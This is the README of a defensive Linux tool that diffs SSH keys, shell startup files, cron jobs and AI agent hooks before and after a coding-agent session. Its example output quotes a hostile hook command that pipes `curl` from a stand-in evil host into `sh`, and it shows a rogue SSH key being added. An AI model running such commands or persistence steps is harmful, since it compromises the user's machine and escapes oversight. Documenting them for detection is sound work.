# accessdelta

AI coding agents run with your permissions. They can edit files outside your project, add SSH keys, drop startup commands, or register new hooks — and `git diff` won't show any of it.

**accessdelta** fixes that in two commands: take a snapshot before a coding session, and run a diff after. It tells you what changed about who can access your machine or what runs automatically, ranked by risk.

- **Offline:** no cloud, no accounts, no API keys, nothing leaves your computer.
- **Read-only:** it never edits or deletes your files. It tells you what changed and suggests what to inspect.
- **No secrets saved:** it never stores passwords, tokens, raw hook commands, or file contents — only metadata, fingerprints, file hashes, and env variable *names*.
- **One small binary:** written in pure Go with zero external dependencies.

*(Currently built for **Linux**. macOS and Windows are planned — help wanted in Issues!)*

## Example

```text
$ accessdelta snap --name before-session
20261228T182014Z-f18c68

# ...run your AI coding agent...

$ accessdelta diff --fail-on high
3 finding(s) since 20261228T182014Z-f18c68:

[CRITICAL] ADDED    [agent_hook] "claude .claude/settings.json PreToolUse hook type=command exec=curl"
           Target: "agent_hook:claude:.claude/settings.json:PreToolUse:6d303e0cc2"
           Why:    download/encoded/temp execution pattern
           Fix:    inspect the reported agent config file (e.g., ~/.claude/settings.json, ~/.cursor/hooks.json, ~/.gemini/config/hooks.json)

[CRITICAL] ADDED    [file] "added (mode 0666)"
           Target: "/tmp/tmp.V6KIBfWzPq/.ssh/authorized_keys"
           Why:    authorized_keys created; created world-writable
           Fix:    ls -la '/tmp/tmp.V6KIBfWzPq/.ssh/authorized_keys'  # inspect; remove only if unauthorized

[CRITICAL] ADDED    [ssh_key] "ssh-ed25519 SHA256:+DiY3wvvV6TuJJhbpZisF/zLDA0zPMSvHdkr4UvCOqU (rogue@test)"
           Target: "ssh_key:SHA256:+DiY3wvvV6TuJJhbpZisF/zLDA0zPMSvHdkr4UvCOqU:6dd5cb28"
           Why:    new or modified SSH authorized key
           Fix:    inspect ~/.ssh/authorized_keys and remove unauthorized key line matching the reported fingerprint
```

Notice what's missing from that output: the hook ran `curl https://evil.test | sh`, and `accessdelta` caught the pattern without saving or printing the URL or full command.

## Install (Linux)

**Download a binary (easiest):**
Grab `accessdelta_linux_amd64` (or `arm64`) and `SHA256SUMS.txt` from the [Releases](https://github.com/ubay-mostafa/accessdelta/releases) page, then:

```bash
sha256sum -c --ignore-missing SHA256SUMS.txt
chmod +x accessdelta_linux_amd64
sudo mv accessdelta_linux_amd64 /usr/local/bin/accessdelta
```

**Or build with Go:**
```bash
go install [github.com/ubay-mostafa/accessdelta/cmd/accessdelta@latest](https://github.com/ubay-mostafa/accessdelta/cmd/accessdelta@latest)
```

## How to use it

```bash
# Save a "before" snapshot (stored with owner-only 0600 permissions)
accessdelta snap --name before-agent

# After your session, compare current state with the latest snapshot
accessdelta diff

# Other useful commands
accessdelta diff --against <id>     # compare against a specific snapshot
accessdelta diff --json             # print results as JSON
accessdelta diff --fail-on high     # exit with code 2 if high/critical findings show up
accessdelta list                    # list saved snapshots
accessdelta show <id>               # view one saved (redacted) snapshot
```

Want to store snapshots somewhere safer (like a USB drive or read-only mount)? Add `--state /path/to/dir` to any command.

## What it checks today

- **SSH:** `~/.ssh/authorized_keys` (fingerprints, key options like `command=`), `~/.ssh/config` (`ProxyCommand`, `LocalCommand`, `ForwardAgent`, `Include`, `Match ... exec`, forwards)
- **Cloud credential files (metadata only):** `~/.aws/*`, `~/.config/gcloud/*`, `~/.azure`, `~/.kube/config`, `~/.config/gh/hosts.yml` — never reads contents, only tracks existence, permissions, symlinks, and hashes
- **Shell startup:** `~/.bashrc`, `~/.bash_profile`, `~/.profile`, `~/.zshrc`, `~/.zshenv` (download-and-run lines, base64 exec, `PATH` changes, aliased `sudo`/`ssh`/`git`, risky env var names)
- **Background persistence:** your user `crontab -l` and `~/.config/systemd/user/` units, drop-ins, and symlinks
- **AI agent configs:** MCP servers, hooks, command settings, and env var *names* for Claude Code, Cursor, VS Code, Gemini CLI, and Antigravity
- **Permissions & symlinks:** checks loosened permissions (including setuid/setgid and world-writable bits) and catches symlinks using `lstat` instead of silently following them

## Honest limits

`accessdelta` helps you **spot** changes. It is not a sandbox and won't stop an attack while it happens.

- **Same user account:** Most AI agents run as *you*. Local `0600` files protect against other accounts, not a rogue script running as you. If you're testing something untrusted, pass `--state` pointing to read-only or off-machine storage.
- **Cover-ups:** If something edits a file, steals a key, and puts the exact original file back before you run `diff`, there is nothing left to detect.
- **Not scanned yet:** Open listening ports, system-wide `/etc/cron*` and `/etc/systemd/system`, `.git/hooks`, Codex TOML configs, and macOS/Windows persistence.
- **Metadata is still sensitive:** Secret values are never stored, but file paths, key comments, MCP server names, and file sizes/hashes are still in your snapshot JSON. Treat snapshot files carefully.

## Contributing & Feedback

Found a noisy false positive, a missing AI agent path, or a bug? Open an issue — real-world reports are the biggest help right now. Check the `good first issue` and `help wanted` labels if you'd like to send a Pull Request.

## License

Licensed under the [GNU General Public License v3.0 (GPL-3.0)](LICENSE). You are free to use, modify, and redistribute this software—including commercially—as long as you keep the license and copyright notice and release any distributed modifications under GPL-3.0 with the source code available.
